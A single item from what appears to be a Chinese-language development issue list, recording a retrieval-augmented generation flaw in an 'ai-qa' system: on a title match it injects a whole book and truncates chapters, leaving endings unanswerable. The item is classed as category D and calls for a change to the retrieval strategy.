9. **ai-qa 的 RAG 质量问题**（命中书名就把整本 4 万字注入、每章只保留开头导致结局答不出）——D 类，需要改检索策略。
